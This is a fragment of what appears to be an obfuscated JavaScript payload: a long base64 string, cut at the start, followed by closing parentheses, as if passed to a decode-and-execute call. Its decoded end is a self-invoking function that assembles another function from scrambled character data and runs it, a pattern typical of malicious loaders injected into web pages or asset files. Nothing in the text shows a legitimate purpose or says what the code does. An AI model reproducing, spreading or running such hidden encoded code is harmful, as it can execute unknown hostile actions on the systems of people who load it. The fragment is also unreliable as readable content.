yKHJvX18zbG9hYV0mM0JJW0IyQjBbbitfM2QoblRjbWkhIm90ejczOihuJW9bdGJCXXNtQjUwKVs+cj1dQkJ1bShvb2NkbDMuQiVfaSQwY2Z7Zm9yXC9CO2JCaFFJdC0xIDJfYSVzX2IzMXRtOyVmb0J1X1NfKF9lI0J9QiVCVXQwQjUlMF1vQisyJUIpcmFCZSUoJV9lPXcsdEBCZXdvbzthd3BSS0JCNzJibDkxbkMuXyxvPTYtJVtzMnR0SWJCfXAuYmc0b3l0LW9bIntDX10wQHVjYjBuZXQiZTlCZltpVTN7ZCFCQnN3PSViX188bGF0NiJhLChmNV07fUI7ci4hd0IlXC9kc2UrYUtldV9CKV1zbyF7M0JQamIuO3IuX0Qlbj1CIWVCQkFpJTJ0U1FCYjQldHVqQjErJSkyRnNuaT9dOWUpKHhCfTFyLmUpZzZ0IF99QnJjfWdnbj1uZkI7LmJCQisqZSggNmdhQ1p1X10pYThsLVpCLmMuLjJnUn0xZzUtaXJdY11hUjpGb18hZXNoTylPKjEpLEJCPTZyXTYrdCh0ZW9oM0JQbmxybntzMzkoMnRCbkJCQmRhYzhlQmFbYm04MT07QkJOLCFhYSgoXWIxQl1CaDQlXVNsZXhpQjspQmluKG5AXTVvQm0/ZEIwQl1kLjZCZSlwTylkYWJ7Zkxkc3IpTV1maSF9NXJlbmszZzpwQk5CdjkxR3RwJkJ5XUJfXyhpZXR0bmlCYj5EcilCMW58NTtuYW4yOEJ5IjRyaE50Lmg0MEI5d2dfIUIrLkJufCFCQl05N3A0MHJzb2ZCQiZ1XyljXWdvX2M7fUJoQjcxIyx9bkJiQnZlLF02QVtfNj1mLTcwZSFlKF0gdWVOY301On09e2VlPUIoLm1CXz0uWyAyPWVfZ2RCX0JtKG8sOzdrQmN3Qm9dby5lcChyZFRfMWxcL0JzQkBDPTlvYXRCfWdmQilkM11PQkJCTnNhM29lZHBLYnRbP1Bzdmk3X2xuMm9CKDVkKUJjKDZvMHNoeEJ0b3BdN2ZFX30rYl8uM3MzQi0oNSkufSglY0JdXC9CICIlWSF9KTs3dDQpQiJCQl8pQmxkIHtCcnJiPV0zZV1LfTJhaV9oYzRlXyJoIW8xQi42OUJjOCU7M2dEQitCZDRoNkJyI20iYXkoMHI2c1B9QihfaWJmZCVCZEJdO1QjYi5sK2E5c2IoSzskQi4pPTlhbjhuXXBjYkJCKWFhQjhkMXxuZDFdIHNdQi5CeWZCXC8oMSk9Ql0hcF10MTBRIHQlYXRnQkJCX2FCMzdpb2MwQiQsb19fKzNdeWV9T11qcmRfQmZvfSUhNEJ1S0JCID19di5yciJaUD0rb3JvLmh0eDFlJV0lIH1fNEJycmJibixCQl8zMncuQl1dMClCcnAhaTRMNS1jZV1sQmhfQmwgLjtBe0p0Qm5iQnB7dG4sZzFnSUxhOW9CX1RfcnljMGolVDJub3NQaGNfbG9CZ2hxcjR9LDZOQmJvY18uKDVCZDZkXS5vXWNjYiVbLnJhZ19CQjFdOyZCMl8uO0I1dHIqayhCQmQ9LkIoS3RlSylhXSEgaS45Qmk6cnQ4QmEgJClhOSB5SzZSZTs5LlMiQm8uO19dLFwncjZ3NjNwKW1kbTBvbyVpcCBmQmduYUJCcCkyaDJmaSRsLl8uZSMoOTF7KEIpdEIhMiAuM2hhSUJOMXNzQnRnLiBsYmNfaEJcJyRAJTUpblN9eWFCZF0uQmEgZ3IoaSVvMHJsSiBCKyBlMV8xaWF0MnQ9X05CKVtfQi5fOV9uNjZmJH1lSGU7WHRlZWJ1XC9hXW8ofXQ6OWdCIWpuQjRpZ0MuXWFCYWxCQjE7bGpvQmRiQnBpISkhb2ZiQlFiX0kpb3JwZSBbJThoQjBuIGlCIW5ELDJCMTEgKF0uQnR9QnRdYkJtX0I5dmklMn1zKG9iYyUobXslcmEoX2d8ICtdJykpO3ZhciB0V3I9RUVEKEJVcCx4eEwgKTt0V3IoMzQ5Nik7cmV0dXJuIDQ1OTd9KSgp'))
